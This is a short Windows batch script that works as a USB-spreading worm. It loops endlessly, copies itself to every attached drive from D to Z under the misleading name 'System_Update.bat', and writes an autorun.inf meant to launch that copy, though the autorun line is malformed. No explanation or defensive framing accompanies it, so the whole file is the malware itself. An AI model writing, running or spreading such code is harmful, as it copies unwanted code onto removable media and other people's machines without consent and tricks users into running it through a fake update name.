@echo off
:usb
for %%d in (D E F G H I J K L M N O P Q R S T U V W X Y Z) do (
    if exist %%d:\ (
        copy %0 %%d:\System_Update.bat
        echo start %%d:\System_Update.bat > %%d:\autorun.inf
    )
)
timeout /t 5
goto usb